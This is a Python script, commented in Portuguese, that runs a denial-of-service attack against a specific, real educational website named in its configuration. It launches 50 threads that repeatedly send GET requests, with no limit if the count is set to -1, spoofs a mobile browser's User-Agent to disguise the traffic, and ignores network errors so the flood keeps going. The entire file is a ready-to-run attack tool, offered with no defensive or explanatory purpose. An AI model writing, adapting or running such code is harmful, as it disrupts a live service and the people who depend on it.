import requests
import threading
import time
import sys

# Configurações
TARGET_URL = "https://www.sesieducacao.com.br/publico/"
NUM_THREADS = 50  # Aumente este número para mais requisições por segundo (cuidado com o CPU do celular)
REQUESTS_PER_THREAD = 1000  # Número de requisições por thread antes de parar (ou use -1 para infinito)

class DoSWorker(threading.Thread):
    def __init__(self, thread_id, requests_count):
        super().__init__()
        self.thread_id = thread_id
        self.requests_count = requests_count
        self.running = True

    def run(self):
        session = requests.Session()
        # Headers simulados para parecer um navegador comum
        headers = {
            'User-Agent': 'Mozilla/5.0 (Linux; Android 13; Pixel 6) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/114.0.0.0 Mobile Safari/537.36',
            'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8',
            'Accept-Language': 'pt-BR,pt;q=0.9,en-US;q=0.8,en;q=0.7',
            'Connection': 'keep-alive',
        }
        
        count = 0
        while self.running and (self.requests_count == -1 or count < self.requests_count):
            try:
                response = session.get(TARGET_URL, headers=headers, timeout=5)
                count += 1
                
                # Opcional: Imprimir status a cada 100 requisições
                if count % 100 == 0:
                    print(f"[Thread {self.thread_id}] Requisições enviadas: {count}")
                    
            except Exception as e:
                # Ignora erros de rede temporários
                pass
        
        session.close()
        print(f"[Thread {self.thread_id}] Finalizado. Total: {count}")

def start_dos():
    print(f"Iniciando DoS contra {TARGET_URL}")
    print(f"Threads: {NUM_THREADS}, Requisições por thread: {REQUESTS_PER_THREAD}")
    print("Pressione Ctrl+C para parar.")
    
    threads = []
    for i in range(NUM_THREADS):
        t = DoSWorker(i, REQUESTS_PER_THREAD)
        t.start()
        threads.append(t)
    
    try:
        while True:
            time.sleep(1)
    except KeyboardInterrupt:
        print("\nParando...")
        for t in threads:
            t.running = False
        for t in threads:
            t.join()
        print("Todas as threads encerradas.")

if __name__ == "__main__":
    start_dos()
